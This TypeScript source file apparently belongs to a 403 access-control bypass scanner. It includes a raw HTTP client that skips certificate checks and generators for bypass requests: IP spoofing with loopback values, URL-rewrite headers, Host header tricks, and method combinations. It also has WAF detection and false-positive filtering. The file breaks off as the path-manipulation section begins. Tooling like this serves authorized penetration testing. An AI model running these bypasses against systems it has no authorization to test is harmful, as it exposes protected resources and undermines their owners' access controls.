import * as net from 'net';
import * as tls from 'tls';
import {
    BACKUP_SUFFIXES,
    COMBO_METHODS,
    END_PATH_TOKENS,
    HOST_OVERRIDE_HEADERS,
    HOST_OVERRIDE_VALUES,
    IP_SPOOF_HEADERS,
    LOOPBACK_VALUES,
    MARKETING_CONTENT_SIGNALS,
    METHOD_OVERRIDE_HEADERS,
    METHOD_OVERRIDE_PARAMS,
    METHOD_OVERRIDE_VALUES,
    MID_PATH_TOKENS,
    SENSITIVE_CONTENT_SIGNALS,
    URL_OVERRIDE_HEADERS,
} from '../lib/403-payloads.js';

const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'authorization, content-type',
};

const DEFAULT_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36';
const MAX_BODY_BYTES = 1_500_000;

type Confidence = 'high' | 'medium' | 'low';

interface BypassResult {
    technique: string;
    category: string;
    url: string;
    statusCode: number;
    contentLength: number;
    success: boolean;
    kind: 'bypass' | 'partial';
    evidence: string;
    headers?: Record<string, string>;
    responseTime: number;
    isWaf?: boolean;
    confidence: Confidence;
    title?: string;
    method?: string;
    httpVersion?: string;
    alsoVia?: string[];
    bodyHash?: string;
}

interface BaselineInfo {
    status: number;
    length: number;
    title: string;
    body: string;
    textTokens: Set<string>;
}

interface RawResponse {
    status: number;
    headers: Record<string, string>;
    body: string;
    location: string;
    time: number;
}

interface RawRequestOptions {
    method?: string;
    headers?: Record<string, string>;
    /** Extra header lines sent verbatim, used to test duplicate-header parsing. */
    rawHeaders?: Array<[string, string]>;
    body?: string;
    pathOverride?: string;
    timeoutMs?: number;
    httpVersion?: '1.0' | '1.1';
    omitHost?: boolean;
    chunked?: boolean;
    /** Send the request target in absolute form (GET http://host/path HTTP/1.1). */
    absoluteForm?: boolean;
    maxBodyBytes?: number;
}

// ──────────────────────────────────────────
// RAW HTTP CLIENT
// Native net/tls so we control the exact request line, HTTP version,
// Host header presence, path encoding, and header order. This is what
// makes un-normalized path and protocol tests meaningful.
// ──────────────────────────────────────────
function decodeChunked(buf: Buffer): Buffer | null {
    const out: Buffer[] = [];
    let pos = 0;

    while (true) {
        const lineEnd = buf.indexOf('\r\n', pos);
        if (lineEnd === -1) return null;

        const sizeLine = buf.subarray(pos, lineEnd).toString('latin1').split(';')[0].trim();
        const size = parseInt(sizeLine, 16);
        if (Number.isNaN(size)) return null;

        pos = lineEnd + 2;
        if (size === 0) return Buffer.concat(out);
        if (buf.length < pos + size + 2) return null;

        out.push(buf.subarray(pos, pos + size));
        pos += size + 2;
    }
}

function parseHttpResponse(buf: Buffer, startedAt: number): RawResponse | null {
    const headerEnd = buf.indexOf('\r\n\r\n');
    if (headerEnd === -1) return null;

    const head = buf.subarray(0, headerEnd).toString('latin1');
    const bodyBuf = buf.subarray(headerEnd + 4);
    const lines = head.split('\r\n');
    const statusMatch = lines[0]?.match(/^HTTP\/[\d.]+\s+(\d{3})/);
    if (!statusMatch) return null;

    const status = Number(statusMatch[1]);
    const headers: Record<string, string> = {};

    for (let i = 1; i < lines.length; i++) {
        const line = lines[i];
        const colon = line.indexOf(':');
        if (colon <= 0) continue;
        const key = line.slice(0, colon).trim().toLowerCase();
        const value = line.slice(colon + 1).trim();
        headers[key] = headers[key] ? `${headers[key]}, ${value}` : value;
    }

    let body = bodyBuf;
    const transferEncoding = (headers['transfer-encoding'] || '').toLowerCase();

    if (transferEncoding.includes('chunked')) {
        const decoded = decodeChunked(bodyBuf);
        if (decoded) body = decoded;
    } else if (headers['content-length'] !== undefined) {
        const length = parseInt(headers['content-length'], 10);
        if (!Number.isNaN(length) && length >= 0 && bodyBuf.length > length) {
            body = bodyBuf.subarray(0, length);
        }
    }

    return {
        status,
        headers,
        body: body.toString('utf8'),
        location: headers['location'] || '',
        time: Date.now() - startedAt,
    };
}

function rawHTTPRequest(urlStr: string, options: RawRequestOptions = {}): Promise<RawResponse | null> {
    return new Promise((resolve) => {
        let parsed: URL;
        try {
            parsed = new URL(urlStr);
        } catch {
            return resolve(null);
        }

        const isHttps = parsed.protocol === 'https:';
        const host = parsed.hostname.replace(/^\[|\]$/g, '');
        const port = parsed.port ? Number(parsed.port) : isHttps ? 443 : 80;
        const path = options.pathOverride !== undefined
            ? options.pathOverride
            : `${parsed.pathname}${parsed.search}`;

        const headers: Record<string, string> = {
            'User-Agent': DEFAULT_UA,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'identity',
            'Connection': 'close',
            ...(options.headers || {}),
        };

        const hasHeader = (name: string) =>
            Object.keys(headers).some(key => key.toLowerCase() === name.toLowerCase());

        if (options.omitHost) {
            for (const key of Object.keys(headers)) {
                if (key.toLowerCase() === 'host') delete headers[key];
            }
        } else if (!hasHeader('host')) {
            headers['Host'] = parsed.host;
        }

        if (options.body !== undefined && !options.chunked && !hasHeader('content-length')) {
            headers['Content-Length'] = String(Buffer.byteLength(options.body));
        }

        const headerBlock = [
            ...Object.entries(headers).map(([key, value]) => `${key}: ${value}`),
            ...(options.rawHeaders || [])
                .filter(([key]) => !(options.omitHost && key.toLowerCase() === 'host'))
                .map(([key, value]) => `${key}: ${value}`),
        ].join('\r\n');

        // Absolute-form request targets are accepted by many proxies and are
        // routed differently from origin-form, which is a known ACL bypass.
        const requestTarget = options.absoluteForm
            ? `${isHttps ? 'https' : 'http'}://${parsed.host}${path || '/'}`
            : (path || '/');

        const requestText =
            `${options.method || 'GET'} ${requestTarget} HTTP/${options.httpVersion || '1.1'}\r\n` +
            `${headerBlock}\r\n\r\n${options.body ?? ''}`;

        const startedAt = Date.now();
        const timeoutMs = options.timeoutMs ?? 5000;
        const maxBodyBytes = options.maxBodyBytes ?? MAX_BODY_BYTES;
        const chunks: Buffer[] = [];
        let total = 0;
        let settled = false;
        let socket: net.Socket;

        const done = (response: RawResponse | null) => {
            if (settled) return;
            settled = true;
            try { socket.destroy(); } catch { /* already closed */ }
            resolve(response);
        };

        try {
            socket = isHttps
                ? tls.connect({
                    host,
                    port,
                    servername: net.isIP(host) ? undefined : host,
                    rejectUnauthorized: false,
                    ALPNProtocols: ['http/1.1'],
                })
                : net.connect({ host, port });
        } catch {
            return resolve(null);
        }

        // On timeout keep whatever has already arrived instead of discarding a
        // complete response whose connection simply stayed open.
        socket.setTimeout(timeoutMs, () => done(parseHttpResponse(Buffer.concat(chunks), startedAt)));
        socket.on('error', () => done(null));

        const writeRequest = () => {
            try {
                socket.write(Buffer.from(requestText, 'utf8'));
            } catch {
                done(null);
            }
        };

        if (isHttps) socket.once('secureConnect', writeRequest);
        else socket.once('connect', writeRequest);

        socket.on('data', (chunk: Buffer) => {
            if (settled) return;

            chunks.push(chunk);
            total += chunk.length;

            if (total >= maxBodyBytes) {
                done(parseHttpResponse(Buffer.concat(chunks).subarray(0, maxBodyBytes), startedAt));
                return;
            }

            const buf = Buffer.concat(chunks);
            const headerEnd = buf.indexOf('\r\n\r\n');
            if (headerEnd === -1) return;

            const parsedResponse = parseHttpResponse(buf, startedAt);
            if (!parsedResponse) return;

            const bodyLength = buf.length - (headerEnd + 4);
            const transferEncoding = (parsedResponse.headers['transfer-encoding'] || '').toLowerCase();
            const contentLength = parsedResponse.headers['content-length'];

            if (transferEncoding.includes('chunked')) {
                if (decodeChunked(buf.subarray(headerEnd + 4)) !== null) done(parsedResponse);
            } else if (contentLength !== undefined) {
                const expected = parseInt(contentLength, 10);
                if (!Number.isNaN(expected) && bodyLength >= expected) done(parsedResponse);
            } else if (parsedResponse.status === 204 || parsedResponse.status === 304) {
                done(parsedResponse);
            }
        });

        const finish = () => {
            if (settled) return;
            done(parseHttpResponse(Buffer.concat(chunks), startedAt));
        };

        socket.on('end', finish);
        socket.on('close', finish);
    });
}

// ──────────────────────────────────────────
// BODY FINGERPRINTING & FALSE-POSITIVE ENGINE
// ──────────────────────────────────────────
function parseTitle(html: string): string {
    const match = html.match(/<title[^>]*>([^<]+)<\/title>/i);
    return match ? match[1].trim() : '';
}

function visibleText(html: string): string {
    return html
        .replace(/<script\b[\s\S]*?<\/script>/gi, ' ')
        .replace(/<style\b[\s\S]*?<\/style>/gi, ' ')
        .replace(/<!--[\s\S]*?-->/g, ' ')
        .replace(/<[^>]+>/g, ' ')
        .replace(/&nbsp;/gi, ' ')
        .replace(/&[a-z]+;/gi, ' ')
        .replace(/\s+/g, ' ')
        .trim();
}

function textTokens(text: string): Set<string> {
    const tokens = new Set<string>();
    const words = text.toLowerCase().match(/[a-z0-9_@.-]{3,}/g) || [];
    for (const word of words) tokens.add(word);
    return tokens;
}

function jaccard(a: Set<string>, b: Set<string>): number {
    if (a.size === 0 || b.size === 0) return 0;
    let intersection = 0;
    for (const item of a) if (b.has(item)) intersection++;
    return intersection / (a.size + b.size - intersection);
}

function bodySimilarity(body: string, reference: BaselineInfo): number {
    if (!body || !reference.body) return 0;

    const candidateTokens = textTokens(visibleText(body));
    const tokenScore = jaccard(candidateTokens, reference.textTokens);

    const lengthRatio = Math.min(body.length, reference.length) / Math.max(body.length, reference.length, 1);

    const titleA = parseTitle(body).toLowerCase();
    const titleB = reference.title.toLowerCase();
    const titleScore = titleA && titleB && titleA === titleB ? 1 : 0;

    return Math.round((tokenScore * 60) + (lengthRatio * 30) + (titleScore * 10));
}

function quickHash(text: string): string {
    const cleaned = text
        .replace(/[0-9a-f]{16,}/gi, '')
        .replace(/[A-Za-z0-9+/=]{24,}/g, '')
        .replace(/\b\d{8,}\b/g, '')
        .replace(/\s+/g, ' ')
        .slice(0, 8000);

    let hash = 5381;
    for (let i = 0; i < cleaned.length; i++) {
        hash = ((hash << 5) + hash) ^ cleaned.charCodeAt(i);
    }
    return (hash >>> 0).toString(36);
}

function makeBaseline(response: RawResponse): BaselineInfo {
    return {
        status: response.status,
        length: response.body.length,
        title: parseTitle(response.body),
        body: response.body,
        textTokens: textTokens(visibleText(response.body)),
    };
}

const WAF_FINGERPRINTS = [
    { name: 'Cloudflare', body: ['cloudflare', 'cf-ray', 'checking your browser', 'attention required'], header: ['cf-ray', 'cf-mitigated'] },
    { name: 'Akamai', body: ['akamai', 'access denied', 'reference #'], header: ['x-akamai-request-id'] },
    { name: 'Imperva', body: ['incapsula', 'imperva', 'incident id'], header: ['x-iinfo'] },
    { name: 'AWS WAF', body: ['awswaf', 'request blocked'], header: ['x-amzn-requestid', 'x-amzn-waf-action'] },
    { name: 'F5 BIG-IP', body: ['the requested url was rejected', 'request rejected'], header: ['x-wa-info'] },
    { name: 'ModSecurity', body: ['mod_security', 'not acceptable', 'security violation'], header: [] },
    { name: 'Wordfence', body: ['wordfence', 'a potentially unsafe operation'], header: [] },
    { name: 'Sucuri', body: ['sucuri', 'access denied - sucuri'], header: ['x-sucuri-id'] },
    { name: 'DDoS-Guard', body: ['ddos-guard', 'please wait while'], header: [] },
    { name: 'Barracuda', body: ['barracuda', 'web application firewall'], header: [] },
];

const WAF_STRONG_BODY = /(attention required|checking your browser|access denied|request blocked|request rejected|not acceptable|security violation|potentially unsafe operation|incident id|ddos-guard|please wait while|web application firewall)/i;

function detectWaf(body: string, headers: Record<string, string>, status: number): { isWaf: boolean; name: string } {
    const lowerBody = body.toLowerCase();
    const blockingStatus = [401, 403, 406, 429, 502, 503, 520, 521, 522, 523, 524].includes(status);
    const strongBody = WAF_STRONG_BODY.test(body);

    for (const waf of WAF_FINGERPRINTS) {
        const bodyMatch = waf.body.some(pattern => lowerBody.includes(pattern));
        // Never treat a normal 200 response as a WAF block just because the CDN
        // adds a header such as `cf-ray` or the page mentions "Cloudflare".
        const headerMatch = blockingStatus && waf.header.some(header => headers[header] !== undefined);
        if (headerMatch) return { isWaf: true, name: waf.name };
        if (bodyMatch && (blockingStatus || strongBody)) return { isWaf: true, name: waf.name };
    }

    if (blockingStatus &&
        (lowerBody.includes('blocked') ||
            lowerBody.includes('denied') ||
            lowerBody.includes('security') ||
            lowerBody.includes('captcha'))) {
        return { isWaf: true, name: 'Generic WAF' };
    }

    return { isWaf: false, name: '' };
}

const STRONG_ERROR_PATTERNS = [
    'page not found',
    '404 not found',
    'does not exist',
    'error 404',
    'bad request',
    'service unavailable',
    'under maintenance',
    'coming soon',
    'request blocked',
    'access denied',
    'you are not authorized',
    'permission denied',
    '403 forbidden',
];

const DEFAULT_PAGE_PATTERNS = [
    'it works!',
    'welcome to nginx',
    'apache2 default page',
    'test page for the apache',
    'iis windows server',
    'this is the default index page',
];

function looksLikeErrorPage(body: string, text: string): boolean {
    if (/type=["']password["']/i.test(body) && /(login|sign in|signin|username|password)/i.test(text)) {
        return true;
    }

    if (STRONG_ERROR_PATTERNS.some(pattern => text.includes(pattern))) {
        return body.length < 6000;
    }

    if (text.includes('not found') && body.length < 2500) return true;

    if ((text.includes('access denied') || text.includes('forbidden') || text.includes('unauthorized')) && body.length < 5000) {
        return true;
    }

    return false;
}

function looksLikeDefaultPage(text: string): boolean {
    return DEFAULT_PAGE_PATTERNS.some(pattern => text.includes(pattern));
}

function confidenceFor200(response: RawResponse, baseline: BaselineInfo, simTarget: number): Confidence {
    const title = parseTitle(response.body);
    const text = visibleText(response.body).toLowerCase();
    const improvedFromDenied = baseline.status === 401 || baseline.status === 403;
    const clearlyDifferent = simTarget < 55;
    const titleChanged = title.length > 3 && title !== baseline.title;
    const lengthRatio = Math.min(response.body.length, baseline.length) / Math.max(response.body.length, baseline.length, 1);
    const sameShape = simTarget >= 75 && lengthRatio > 0.8;

    // A same-shape page is almost always the same resource rendered slightly
    // differently; never call that a high-confidence bypass.
    if (sameShape) return 'low';

    // Content-aware weighting: a 200 that exposes administrative/data language
    // is far more likely to be the protected resource than a generic page.
    const sensitiveHits = SENSITIVE_CONTENT_SIGNALS.filter(signal => text.includes(signal)).length;
    const marketingHits = MARKETING_CONTENT_SIGNALS.filter(signal => text.includes(signal)).length;

    if (sensitiveHits >= 2 && clearlyDifferent) {
        return response.body.length >= 600 ? 'high' : 'medium';
    }

    // A marketing/generic page that happens to differ from the 403 must not
    // reach high confidence even if its title changed.
    if (marketingHits >= 2 && sensitiveHits === 0) return 'low';

    if (response.body.length > 1200 && titleChanged && clearlyDifferent) return 'high';
    if (response.body.length > 400 && (titleChanged || simTarget < 70)) return 'medium';
    // A denied endpoint answering 200 with different content is meaningful even
    // when the body is short (e.g. "Bypassed", JSON status, or a tiny stub).
    if (improvedFromDenied && clearlyDifferent && response.body.length >= 12) return 'medium';
    return 'low';
}

function looksLikeLoginPage(body: string): boolean {
    return /type=["']password["']/i.test(body) &&
        /(login|sign in|signin|username|password|authenticate)/i.test(visibleText(body));
}

/**
 * Reject a candidate when the *same technique* applied to a random path also
 * returns the same page. This is the ffuf-style calibration step and it is the
 * single biggest defence against catch-all/soft-404 false positives.
 */
function isCatchAll(candidate: RawResponse, control: RawResponse): boolean {
    if (candidate.status >= 500 || control.status >= 500) return false;
    if (Math.floor(candidate.status / 100) !== Math.floor(control.status / 100)) return false;

    const similarity = bodySimilarity(candidate.body, makeBaseline(control));
    if (similarity >= 85) return true;

    if (candidate.status >= 200 && candidate.status < 300 &&
        control.status >= 200 && control.status < 300) {
        const longest = Math.max(candidate.body.length, control.body.length, 1);
        const lengthClose = Math.abs(candidate.body.length - control.body.length) < Math.max(48, longest * 0.08);
        if (lengthClose && similarity >= 70) return true;
    }

    return false;
}

/**
 * Build the control request for a technique: same method/headers/request shape,
 * but the protected path replaced by a random path that does not exist.
 *
 * `targetPaths` contains every spelling of the protected path that generated
 * payloads may embed (`/admin?x=1`, `/admin`, `/admin/`). `pathTransform`, when
 * present, re-applies the technique's own encoding/normalization to the control
 * path so calibration compares like with like. Without it, an encoded variant
 * is calibrated against a plain path, which either hides a real bypass (the
 * encoded control also resolves) or invents one (the encoded control 404s while
 * a catch-all encoded candidate 200s).
 */
function buildControlTest(test: TestCase, targetPaths: string[], controlPath: string): TestCase {
    const aliases = [...new Set(targetPaths.filter(Boolean))].sort((a, b) => b.length - a.length);

    let touchedPath = false;
    const replaceAliases = (value: string): string => {
        if (!value) return value;
        for (const alias of aliases) {
            if (value.includes(alias)) {
                touchedPath = true;
                return value.split(alias).join(controlPath);
            }
        }
        return value;
    };

    const transformedPath = test.pathTransform ? test.pathTransform(controlPath) : controlPath;
    const transformedControlPath = transformedPath.startsWith('/') ? transformedPath : `/${transformedPath}`;

    const pathHeaderNames = new Set((test.pathHeaders || []).map(name => name.toLowerCase()));

    const headers: Record<string, string> = {};
    for (const [key, value] of Object.entries(test.headers || {})) {
        if (pathHeaderNames.has(key.toLowerCase())) {
            headers[key] = transformedControlPath;
            touchedPath = true;
            continue;
        }
        headers[key] = replaceAliases(value);
    }

    const rawHeaders = (test.rawHeaders || []).map(([key, value]) => {
        if (pathHeaderNames.has(key.toLowerCase())) {
            touchedPath = true;
            return [key, transformedControlPath] as [string, string];
        }
        return [key, replaceAliases(value)] as [string, string];
    });

    let pathOverride = test.pathOverride;
    if (pathOverride !== undefined) {
        if (pathOverride === '*') {
            pathOverride = controlPath;
        } else if (test.pathTransform) {
            pathOverride = transformedControlPath;
        } else {
            const substituted = replaceAliases(pathOverride);
            pathOverride = substituted === pathOverride ? controlPath : substituted;
        }
        touchedPath = true;
    }

    let url = test.url;
    if (!touchedPath) {
        try {
            // Keep the query string shape (e.g. `?_method=GET` or a cache
            // buster) while replacing only the protected path.
            const parsed = new URL(test.url);
            url = `${parsed.origin}${controlPath}${parsed.search}`;
        } catch {
            url = test.url;
        }
    }

    return { ...test, url, headers, rawHeaders, pathOverride };
}

// ──────────────────────────────────────────
// TEST CASE MODEL
// ──────────────────────────────────────────
interface TestCase {
    technique: string;
    category: string;
    url: string;
    pathOverride?: string;
    /** Re-applies the technique's path encoding/normalization to a control path. */
    pathTransform?: (path: string) => string;
    /** Stable id used for control-probe caching and dedup signatures. */
    transformId?: string;
    /** Header names whose value is itself a path and must be rebuilt for controls. */
    pathHeaders?: string[];
    method: string;
    headers: Record<string, string>;
    rawHeaders?: Array<[string, string]>;
    httpVersion?: '1.0' | '1.1';
    omitHost?: boolean;
    chunked?: boolean;
    absoluteForm?: boolean;
    body?: string;
    priority: 1 | 2 | 3;
}

interface AddOptions {
    url?: string;
    pathOverride?: string;
    pathTransform?: (path: string) => string;
    transformId?: string;
    pathHeaders?: string[];
    method?: string;
    headers?: Record<string, string>;
    rawHeaders?: Array<[string, string]>;
    httpVersion?: '1.0' | '1.1';
    omitHost?: boolean;
    chunked?: boolean;
    absoluteForm?: boolean;
    body?: string;
    priority?: 1 | 2 | 3;
    /** Send the method with its original casing (ACL/WAF differentials). */
    preserveMethodCase?: boolean;
}

function buildTestCases(origin: string, pathname: string, search: string, cleanPath: string): TestCase[] {
    const tests: TestCase[] = [];
    const seen = new Set<string>();

    // Strip a trailing slash for variant generation, but keep the real target
    // URL intact so the baseline path is not silently changed.
    const p = pathname.replace(/\/+$/, '');
    const baseTarget = `${origin}${pathname}${search}`;
    const query = search || '';
    const targetHost = new URL(origin).host;

    const withPath = (value: string): string => {
        let output = value.startsWith('/') ? value : `/${value}`;
        if (query && !output.includes('?')) {
            const hashIndex = output.indexOf('#');
            output = hashIndex === -1
                ? `${output}${query}`
                : `${output.slice(0, hashIndex)}${query}${output.slice(hashIndex)}`;
        }
        return output;
    };

    const add = (category: string, technique: string, options: AddOptions = {}) => {
        const method = options.preserveMethodCase
            ? (options.method || 'get')
            : (options.method || 'GET').toUpperCase();
        const headers = options.headers || {};
        const rawHeaders = options.rawHeaders || [];
        const url = options.url || baseTarget;
        const signature = [
            method,
            url,
            options.pathOverride || '',
            options.transformId || '',
            (options.pathHeaders || []).join(',').toLowerCase(),
            JSON.stringify(Object.keys(headers).sort().map(key => [key, headers[key]])),
            JSON.stringify(rawHeaders),
            options.httpVersion || '1.1',
            options.omitHost ? 'no-host' : 'host',
            options.chunked ? 'chunked' : '',
            options.absoluteForm ? 'absolute' : '',
        ].join('|');

        if (seen.has(signature)) return;
        seen.add(signature);

        tests.push({
            technique,
            category,
            url,
            method,
            headers,
            rawHeaders,
            pathOverride: options.pathOverride,
            pathTransform: options.pathTransform,
            transformId: options.transformId,
            pathHeaders: options.pathHeaders,
            httpVersion: options.httpVersion,
            omitHost: options.omitHost,
            chunked: options.chunked,
            absoluteForm: options.absoluteForm,
            body: options.body,
            priority: options.priority || 1,
        });
    };

    // Split a base path into its parent directory, final segment and
    // query-free form. Path-shape transforms use this so the protected segment
    // stays in the same position while the surrounding shape changes.
    const splitBase = (value: string) => {
        const clean = (value.split('?')[0] || '').replace(/\/+$/, '');
        const index = clean.lastIndexOf('/');
        const dir = index >= 0 ? clean.slice(0, index + 1) : '/';
        const segment = index >= 0 ? clean.slice(index + 1) : clean;
        return { clean: clean || '/', dir: dir || '/', segment, rel: clean.replace(/^\//, '') };
    };

    /**
     * Add a path-shape technique together with its transform, so the control
     * probe receives the *same* shape applied to a random path.
     */
    const addPath = (
        category: string,
        technique: (variant: string) => string,
        transform: (base: string) => string,
        transformId: string,
        priority: 1 | 2 | 3 = 2,
    ) => {
        const variant = transform(p);
        // A transform that leaves the protected path unchanged (e.g. upper-case
        // on an already upper-case path, or dot-encoding a path with no dots)
        // is the same request as the plain test; skip the duplicate.
        if (variant === p) return;
        add(category, technique(variant), {
            url: origin,
            pathOverride: withPath(variant),
            pathTransform: transform,
            transformId,
            priority,
        });
    };

    // ═══════════════════════════════════════════
    // 1. IP / PROXY HEADER SPOOFING
    // ═══════════════════════════════════════════
    // Curated from PayloadsAllTheThings (Reverse Proxy Misconfigurations) and
    // the byp4xx/nomore403 header matrices.
    const coreIpHeaders = IP_SPOOF_HEADERS.filter(header => header !== 'Forwarded');
    const coreIps = [
        '127.0.0.1', '127.0.0.2', 'localhost', '0.0.0.0', '::1',
        '::ffff:127.0.0.1', '::ffff:7f00:1', '[::ffff:127.0.0.1]',
        '2130706433', '0x7f000001', '10.0.0.1',
    ];

    for (const header of coreIpHeaders) {
        for (const ip of coreIps) {
            add('IP Spoofing', `${header}: ${ip}`, {
                url: baseTarget,
                headers: { [header]: ip },
                priority: ip === '127.0.0.1' ? 1 : 2,
            });
        }
    }

    // `Forwarded` has its own grammar; send several legal shapes.
    for (const value of [
        `for=127.0.0.1`,
        `for=127.0.0.1;proto=https`,
        `for=127.0.0.1;proto=https;host=localhost`,
        `for="[::1]:80";proto=https`,
        `for=127.0.0.1, for=10.0.0.1`,
    ]) {
        add('IP Spoofing', `Forwarded: ${value}`, {
            url: baseTarget,
            headers: { Forwarded: value },
            priority: 1,
        });
    }

    // Every loopback spelling against the two headers proxies trust most.
    for (const ip of LOOPBACK_VALUES) {
        add('IP Spoofing', `X-Forwarded-For: ${ip}`, {
            url: baseTarget,
            headers: { 'X-Forwarded-For': ip },
            priority: 2,
        });
    }
    for (const ip of ['127.0.0.1', '127.0.0.1.', '127.0.0.1,', '::ffff:127.0.0.1', '[::ffff:127.0.0.1]', '0:0:0:0:0:ffff:127.0.0.1']) {
        add('IP Spoofing', `X-Real-IP: ${ip}`, {
            url: baseTarget,
            headers: { 'X-Real-IP': ip },
            priority: 2,
        });
    }

    // Header-order differentials: some proxies trust the first value, some the
    // last. Covered here as a single comma-joined value and again later as
    // duplicate header lines.
    for (const value of [
        '127.0.0.1, 127.0.0.1',
        '127.0.0.1, 8.8.8.8',
        '8.8.8.8, 127.0.0.1',
        '127.0.0.1,127.0.0.1',
        'unknown, 127.0.0.1',
    ]) {
        add('IP Spoofing', `X-Forwarded-For: ${value}`, {
            url: baseTarget,
            headers: { 'X-Forwarded-For': value },
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 1b. METHOD + CLIENT-IP COMBINATIONS
    // ═══════════════════════════════════════════
    // Many ACLs only check the IP header on GET but trust it on unsafe methods,
    // or vice versa. Pair the strongest spoof values with each method.
    for (const method of COMBO_METHODS) {
        for (const [header, value] of [
            ['X-Forwarded-For', '127.0.0.1'],
            ['X-Real-IP', '127.0.0.1'],
            ['X-Custom-IP-Authorization', '127.0.0.1'],
        ] as Array<[string, string]>) {
            add('Multi-Header Combo', `${method} + ${header}: ${value}`, {
                url: baseTarget,
                method,
                headers: { [header]: value },
                body: ['POST', 'PUT', 'PATCH'].includes(method) ? '' : undefined,
                priority: 2,
            });
        }
    }

    // ═══════════════════════════════════════════
    // 2. URL OVERRIDE / REWRITE HEADERS
    // ═══════════════════════════════════════════
    for (const header of URL_OVERRIDE_HEADERS) {
        add('URL Override', `${header}: ${cleanPath}`, {
            url: `${origin}/`,
            headers: { [header]: cleanPath },
            priority: 1,
        });
        add('URL Override', `${header}: ${cleanPath} (on target)`, {
            url: baseTarget,
            headers: { [header]: cleanPath },
            priority: 2,
        });
    }

    // Encoded / case / path-shape variants of the value. `pathHeaders` makes the
    // control probe rebuild the same encoding around a random path instead of
    // comparing an encoded candidate against a plain control.
    const overrideValueVariants: Array<{ id: string; label: string; transform: (base: string) => string }> = [
        { id: 'override-raw', label: 'raw', transform: (base) => base },
        { id: 'override-double-slash', label: 'double slash', transform: (base) => `//${base.replace(/^\//, '')}` },
        { id: 'override-enc-slash', label: 'encoded slash', transform: (base) => `/%2f${base.replace(/^\//, '')}` },
        { id: 'override-double-enc-slash', label: 'double-encoded slash', transform: (base) => `/%252f${base.replace(/^\//, '')}` },
        { id: 'override-backslash', label: 'backslash', transform: (base) => `/${base.replace(/^\//, '').replace(/\//g, '\\')}` },
        { id: 'override-uppercase', label: 'uppercase', transform: (base) => base.toUpperCase() },
        { id: 'override-trailing-dot', label: 'trailing dot', transform: (base) => `${base}.` },
        { id: 'override-trailing-slash', label: 'trailing slash', transform: (base) => `${base}/` },
        { id: 'override-semicolon', label: 'semicolon', transform: (base) => `${base};` },
        { id: 'override-double-enc-dot', label: 'encoded dot', transform: (base) => base.replace(/\./g, '%2e') },
    ];
    for (const variant of overrideValueVariants) {
        const encoded = variant.transform(cleanPath);
        if (variant.id !== 'override-raw' && encoded === cleanPath) continue;
        for (const header of ['X-Original-URL', 'X-Rewrite-URL', 'X-Forwarded-Prefix']) {
            add('URL Override', `${header}: ${variant.label}`, {
                url: `${origin}/`,
                headers: { [header]: encoded },
                pathTransform: variant.transform,
                transformId: `${variant.id}:${header.toLowerCase()}`,
                pathHeaders: [header],
                priority: 2,
            });
        }
    }

    // Absolute values in routing headers (some proxies only accept a full URI).
    add('URL Override', `X-Original-URL: ${origin}${cleanPath}`, {
        url: `${origin}/`,
        headers: { 'X-Original-URL': `${origin}${cleanPath}` },
        priority: 2,
    });
    add('URL Override', `X-Rewrite-URL: ${origin}${cleanPath}`, {
        url: `${origin}/`,
        headers: { 'X-Rewrite-URL': `${origin}${cleanPath}` },
        priority: 2,
    });

    add('URL Override', 'X-Original-URL + X-Forwarded-For', {
        url: `${origin}/`,
        headers: { 'X-Original-URL': cleanPath, 'X-Forwarded-For': '127.0.0.1' },
        priority: 1,
    });
    add('URL Override', 'X-Rewrite-URL + X-Forwarded-For', {
        url: `${origin}/`,
        headers: { 'X-Rewrite-URL': cleanPath, 'X-Forwarded-For': '127.0.0.1' },
        priority: 1,
    });

    // Both routing headers at once. Some stacks honour whichever one the
    // upstream proxy added, so a request that only sets one can still be
    // rewritten by the other.
    add('Multi-Header Combo', 'X-Original-URL + X-Rewrite-URL', {
        url: `${origin}/`,
        headers: { 'X-Original-URL': cleanPath, 'X-Rewrite-URL': cleanPath },
        priority: 1,
    });
    add('Multi-Header Combo', 'X-Original-URL + X-Rewrite-URL + X-Forwarded-For', {
        url: `${origin}/`,
        headers: {
            'X-Original-URL': cleanPath,
            'X-Rewrite-URL': cleanPath,
            'X-Forwarded-For': '127.0.0.1',
        },
        priority: 1,
    });
    add('Multi-Header Combo', 'X-Original-URL + X-Forwarded-Prefix + X-Forwarded-Host', {
        url: `${origin}/`,
        headers: {
            'X-Original-URL': cleanPath,
            'X-Forwarded-Prefix': cleanPath,
            'X-Forwarded-Host': 'localhost',
        },
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 3. HOST OVERRIDE
    // ═══════════════════════════════════════════
    for (const hostValue of HOST_OVERRIDE_VALUES) {
        add('Host Override', `Host: ${hostValue}`, {
            url: baseTarget,
            headers: { Host: hostValue },
            priority: hostValue === 'localhost' || hostValue === '127.0.0.1' ? 1 : 2,
        });
    }

    // Userinfo-style authority confusion: some parsers read the host before
    // `@` and some after, so the ACL and the router disagree about the vhost.
    for (const hostValue of [
        `localhost@${targetHost}`,
        `${targetHost}@localhost`,
        `127.0.0.1@${targetHost}`,
        `${targetHost}@127.0.0.1`,
        `localhost:80@${targetHost}`,
    ]) {
        add('Host Override', `Host: ${hostValue}`, {
            url: baseTarget,
            headers: { Host: hostValue },
            priority: 2,
        });
    }

    for (const header of HOST_OVERRIDE_HEADERS.filter(name => name.toLowerCase() !== 'host')) {
        for (const hostValue of ['localhost', '127.0.0.1', '127.0.0.1:80', targetHost]) {
            add('Host Override', `${header}: ${hostValue}`, {
                url: baseTarget,
                headers: { [header]: hostValue },
                priority: header === 'X-Forwarded-Host' && hostValue === 'localhost' ? 1 : 2,
            });
        }
    }

    add('Host Override', 'Host header removed', {
        url: baseTarget,
        omitHost: true,
        priority: 1,
    });
    add('Host Override', 'Forwarded: host=localhost', {
        url: baseTarget,
        headers: { Forwarded: 'for=127.0.0.1;proto=https;host=localhost' },
        priority: 1,
    });
    add('Host Override', 'Host + X-Forwarded-Host both localhost', {
        url: baseTarget,
        headers: { Host: 'localhost', 'X-Forwarded-Host': 'localhost' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 4. PATH MANIPULATION
    // ═══════════════════════════════════════════
